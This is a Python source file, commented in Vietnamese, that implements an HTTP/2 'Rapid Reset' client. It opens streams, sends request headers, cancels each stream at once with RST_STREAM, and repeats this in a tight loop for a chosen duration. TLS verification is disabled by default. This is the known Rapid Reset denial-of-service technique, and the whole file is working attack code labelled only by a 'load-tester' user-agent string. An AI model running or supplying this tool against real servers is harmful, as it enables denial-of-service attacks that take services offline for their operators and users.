import asyncio
import ssl
import h2.connection
import h2.config
import h2.events


class H2RapidResetClient:
    """Client HTTP/2 thực hiện Rapid Reset: mở stream, gửi header, RST ngay lập tức."""

    def __init__(self, host, port, scheme="https", verify_tls=False):
        self.host = host
        self.port = port
        self.scheme = scheme
        self.verify_tls = verify_tls
        self.ctx = self._build_ssl_context() if scheme == "https" else None

    def _build_ssl_context(self):
        ctx = ssl.create_default_context()
        if not self.verify_tls:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["h2"])
        return ctx

    async def _connect(self):
        return await asyncio.open_connection(
            self.host, self.port, ssl=self.ctx, server_hostname=self.host
        )

    async def run(self, streams_per_conn, duration, reset_immediately=True):
        reader, writer = await self._connect()
        config = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
        conn = h2.connection.H2Connection(config=config)
        conn.initiate_connection()
        writer.write(conn.data_to_send())
        await writer.drain()

        authority = f"{self.host}:{self.port}"
        path = "/"
        headers = [
            (":method", "GET"),
            (":authority", authority),
            (":scheme", self.scheme),
            (":path", path),
            ("user-agent", "l7-load-tester/1.0"),
        ]

        # Mở tối đa stream đồng thời theo giới hạn server
        active = 0
        end = asyncio.get_event_loop().time() + duration

        while asyncio.get_event_loop().time() < end:
            while active < streams_per_conn:
                stream_id = conn.get_next_available_stream_id()
                conn.send_headers(stream_id, headers, end_stream=False)
                if reset_immediately:
                    conn.reset_stream(stream_id, error_code=0x8)  # CANCEL
                active += 1
                writer.write(conn.data_to_send())
            await writer.drain()

            # Đọc frame đến từ server để tránh buffer đầy
            try:
                data = await asyncio.wait_for(reader.read(65535), timeout=0.05)
                if not data:
                    break
                conn.receive_data(data)
                events = conn.data_to_send()
                if events:
                    writer.write(events)
                    await writer.drain()
            except asyncio.TimeoutError:
                pass

            active = 0  # reset để vòng lặp tiếp tục mở stream mới

        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass